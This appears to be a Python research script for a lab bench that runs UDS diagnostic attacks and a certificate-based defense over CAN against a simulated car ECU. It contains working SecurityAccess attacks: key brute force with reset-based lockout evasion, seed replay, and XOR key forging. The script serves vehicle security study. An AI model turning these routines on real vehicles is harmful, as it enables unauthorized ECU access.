#!/usr/bin/env python3
"""
uds_can.py -- run the SAME UDS attack/defense demo over real CAN (ISO-TP), on the bench:
    BeagleBone Black  can1  = ECU under test   (run with --role ecu)
    Ubuntu            can0  = attacker/tester  (run with --role attack / --role auth)

It reuses the transport-independent pieces from the DoIP demo:
    ecu_sim.Ecu        -- the UDS state machine (0x10/0x27/0x11/0x29/0x31)
    auth29             -- the 0x29 certificate challenge-response
    isotp_can          -- userspace ISO-TP over raw SocketCAN

Proving the attack is transport-independent is a paper point: identical seed-key breaks
whether the diagnostics ride DoIP/Ethernet or ISO-TP/CAN.

Default physical-addressing CAN IDs (OBD-II style):
    tester -> ECU : 0x7E0      ECU -> tester : 0x7E8

Examples (on the bench):
    # BBB:
    python3 uds_can.py --role ecu --iface can1 --level W2
    python3 uds_can.py --role ecu --iface can1 --level H1 --auth
    # Ubuntu:
    python3 uds_can.py --role attack --iface can0 --attack bruteforce
    python3 uds_can.py --role auth   --iface can0 --flow auth29

Self-test with NO hardware:
    python3 uds_can.py --selftest
"""
import argparse
import os
import time

import ecu_sim
import isotp_can

ECU_TX, ECU_RX = 0x7E8, 0x7E0   # ECU transmits 0x7E8, listens 0x7E0
TST_TX, TST_RX = 0x7E0, 0x7E8   # tester transmits 0x7E0, listens 0x7E8

SID_SA = 0x27
SUB_REQ_SEED, SUB_SEND_KEY = 0x01, 0x02


# --- server -------------------------------------------------------------------
def run_ecu(sock: "isotp_can.IsoTpSocket", ecu: "ecu_sim.Ecu"):
    print("[ecu-can] level=%s auth=%s serving on CAN" % (ecu.level, "on" if ecu.auth else "off"))
    while True:
        try:
            req = sock.recv()
        except TimeoutError:
            continue
        if not req:
            continue
        resp = ecu.handle_uds(req)
        sock.send(resp)


# --- client -------------------------------------------------------------------
class UdsCanClient:
    """Mirrors attacker.DoipTester's surface, but over ISO-TP/CAN."""

    def __init__(self, sock: "isotp_can.IsoTpSocket"):
        self.sock = sock

    def uds(self, payload: bytes) -> bytes:
        self.sock.send(payload)
        return self.sock.recv()

    def request_seed(self) -> bytes:
        r = self.uds(bytes([SID_SA, SUB_REQ_SEED]))
        if r[0] == 0x7F:
            raise RuntimeError("requestSeed NRC 0x%02X" % r[2])
        return r[2:]

    def send_key(self, key: bytes) -> bytes:
        return self.uds(bytes([SID_SA, SUB_SEND_KEY]) + key)

    def ecu_reset(self):
        self.uds(bytes([0x11, 0x01]))


def _unlocked(resp): return len(resp) >= 2 and resp[0] == SID_SA + 0x40


# --- attacks over CAN ---------------------------------------------------------
def attack_bruteforce(client: UdsCanClient, keybits=16, reset_every=False, cap=None):
    seed = client.request_seed()
    print("[brute-can] seed=%s space=%d" % (seed.hex(), 1 << keybits))
    start = time.time()
    limit = cap if cap is not None else (1 << keybits)
    for guess in range(limit):
        resp = client.send_key(guess.to_bytes(keybits // 8, "big"))
        if _unlocked(resp):
            dt = time.time() - start
            print("[brute-can] UNLOCKED key=%s after %d attempts in %.2fs (%.0f/s)" % (guess.to_bytes(keybits//8, "big").hex(), guess+1, dt, (guess+1)/dt))
            return guess + 1, dt
        if resp[0] == 0x7F and resp[2] in (0x36, 0x37) and reset_every:
            client.ecu_reset(); client.request_seed()
    print("[brute-can] exhausted without unlock")
    return limit, time.time() - start


def attack_replay(mk_client):
    """W1 fixed seed: capture the constant key once, replay in a fresh session."""
    c1 = mk_client(); c1.request_seed()
    const = ((0x1122 + 0xABCD) & 0xFFFF).to_bytes(2, "big")  # fixed-seed constant key
    cap = _unlocked(c1.send_key(const))
    c2 = mk_client(); c2.request_seed()
    rep = _unlocked(c2.send_key(const))
    print("[replay-can] captured-unlock=%s replay-in-fresh-session=%s" % (cap, rep))
    return rep


def attack_knownplain(client: UdsCanClient, observed_pair):
    """W3 key=seed^secret: recover secret from one observed (seed,key) pair, forge next."""
    o_seed, o_key = observed_pair
    secret = bytes(a ^ b for a, b in zip(o_seed, o_key))
    seed = client.request_seed()
    forged = bytes(a ^ b for a, b in zip(seed, secret))
    ok = _unlocked(client.send_key(forged))
    print("[known-can] recovered secret=%s forged-unlock=%s" % (secret.hex(), ok))
    return ok


# --- 0x29 over CAN ------------------------------------------------------------
def auth29_flow(client: UdsCanClient, cert_path, key_path):
    import auth29
    cert = auth29.load_cert(cert_path)
    key = auth29.load_key(key_path)
    t0 = time.time()
    r = client.uds(bytes([auth29.SID_AUTHENTICATION, auth29.SUB_REQUEST_CHALLENGE]))
    if r[0] == 0x7F:
        return False, time.time() - t0
    challenge = r[2:]
    sig = auth29.sign_challenge(key, challenge)
    proof = auth29.pack_proof(cert, sig)
    r2 = client.uds(bytes([auth29.SID_AUTHENTICATION, auth29.SUB_SEND_PROOF]) + proof)
    dt = time.time() - t0
    ok = r2[0] == auth29.SID_AUTHENTICATION + 0x40
    gated = client.uds(bytes([0x31, 0x01, 0xF0, 0x00]))[0] == 0x71
    return ok, dt, gated


# --- self-test over in-memory loopback (no CAN needed) ------------------------
def selftest():
    import threading
    import auth29

    def spin_ecu(level, auth=False):
        pair = isotp_can.LoopbackPair()
        srv = isotp_can.IsoTpSocket(pair.a, tx_id=ECU_TX, rx_id=ECU_RX)
        cli = isotp_can.IsoTpSocket(pair.b, tx_id=TST_TX, rx_id=TST_RX)
        secret = {"W1": b"\xAB\xCD", "W2": b"\xAB\xCD", "W3": b"\xDE\xAD\xBE\xEF"}.get(level, os.urandom(16))
        authr = auth29.Authenticator(auth29.load_ca("pki/ca.crt")) if auth else None
        ecu = ecu_sim.Ecu(level, secret, 0.0, 0, authr)
        th = threading.Thread(target=run_ecu, args=(srv, ecu), daemon=True)
        th.start()
        return UdsCanClient(cli)

    # W3 known-plaintext: supply an observed pair consistent with secret DEADBEEF
    secret = bytes.fromhex("deadbeef")
    obs_seed = bytes.fromhex("01020304")
    obs_key = bytes(a ^ b for a, b in zip(obs_seed, secret))
    assert attack_knownplain(spin_ecu("W3"), (obs_seed, obs_key)) is True

    # W2 brute: correctness via computed key, then a short timed brute for mechanism
    c = spin_ecu("W2")
    seed = c.request_seed()
    k = ((int.from_bytes(seed, "big") + 0xABCD) & 0xFFFF).to_bytes(2, "big")
    assert _unlocked(c.send_key(k)), "W2 computed key should unlock"
    attack_bruteforce(spin_ecu("W2"), cap=1500)  # timing sample over loopback

    # W1 replay across fresh sessions (shared ECU instance)
    pair = isotp_can.LoopbackPair()
    srv = isotp_can.IsoTpSocket(pair.a, tx_id=ECU_TX, rx_id=ECU_RX)
    ecu = ecu_sim.Ecu("W1", b"\xAB\xCD", 0.0, 0)
    threading.Thread(target=run_ecu, args=(srv, ecu), daemon=True).start()
    clients = [UdsCanClient(isotp_can.IsoTpSocket(pair.b, tx_id=TST_TX, rx_id=TST_RX))]
    const = ((0x1122 + 0xABCD) & 0xFFFF).to_bytes(2, "big")
    clients[0].request_seed()
    a = _unlocked(clients[0].send_key(const))
    # fresh "session": the fixed seed means the same key works again
    clients[0].request_seed()
    b = _unlocked(clients[0].send_key(const))
    print("[replay-can] unlock=%s replay=%s" % (a, b))
    assert a and b

    # H1 hardened: wrong key rejected, multi-frame not involved
    h = spin_ecu("H1")
    h.request_seed()
    assert not _unlocked(h.send_key(b"\x00" * 16)), "H1 should reject wrong key"

    # 0x29 over CAN: legit cert (multi-frame) authenticates; rogue rejected
    ok, dt, gated = auth29_flow(spin_ecu("H1", auth=True), "pki/tester.crt", "pki/tester.key")
    print("[auth29-can] legit authenticated=%s in %.1f ms, gated routine ok=%s" % (ok, dt*1000, gated))
    assert ok and gated
    rok, _, rgated = auth29_flow(spin_ecu("H1", auth=True), "pki/rogue.crt", "pki/rogue.key")
    print("[auth29-can] rogue authenticated=%s (want False), gated=%s (want False)" % (rok, rgated))
    assert not rok and not rgated

    print("UDS-ON-CAN SELFTEST PASSED")


def main():
    ap = argparse.ArgumentParser(description="UDS over ISO-TP/CAN: attacks + 0x29 defense")
    ap.add_argument("--selftest", action="store_true", help="run in-memory loopback test (no CAN)")
    ap.add_argument("--role", choices=["ecu", "attack", "auth"])
    ap.add_argument("--iface", default="can0")
    ap.add_argument("--level", default="W2", choices=["W1", "W2", "W3", "W4", "H1"])
    ap.add_argument("--auth", action="store_true", help="(ecu) enable 0x29")
    ap.add_argument("--ca", default="pki/ca.crt")
    ap.add_argument("--attack", choices=["bruteforce", "replay", "knownplain"])
    ap.add_argument("--flow", choices=["auth29", "rogue29"])
    ap.add_argument("--reset-every", action="store_true")
    args = ap.parse_args()

    if args.selftest:
        selftest(); return

    if args.role == "ecu":
        t = isotp_can.RawCanTransport(args.iface)
        sock = isotp_can.IsoTpSocket(t, tx_id=ECU_TX, rx_id=ECU_RX)
        secret = (b"\xAB\xCD" if args.level in ("W1", "W2")
                  else b"\xDE\xAD\xBE\xEF" if args.level == "W3" else os.urandom(16))
        authr = None
        if args.auth:                       # 0x29 needs cryptography (Ubuntu-side ECU only)
            import auth29
            authr = auth29.Authenticator(auth29.load_ca(args.ca))
        run_ecu(sock, ecu_sim.Ecu(args.level, secret, 0.0, 0, authr))
        return

    def mk_client():
        t = isotp_can.RawCanTransport(args.iface)
        return UdsCanClient(isotp_can.IsoTpSocket(t, tx_id=TST_TX, rx_id=TST_RX))

    if args.role == "attack":
        if args.attack == "bruteforce":
            attack_bruteforce(mk_client(), reset_every=args.reset_every)
        elif args.attack == "replay":
            attack_replay(mk_client)
        elif args.attack == "knownplain":
            print("[known-can] provide the observed (seed,key) pair in code/args for a live run")
    elif args.role == "auth":
        cert, key = ("pki/tester.crt", "pki/tester.key") if args.flow == "auth29" else ("pki/rogue.crt", "pki/rogue.key")
        print(auth29_flow(mk_client(), cert, key))


if __name__ == "__main__":
    main()
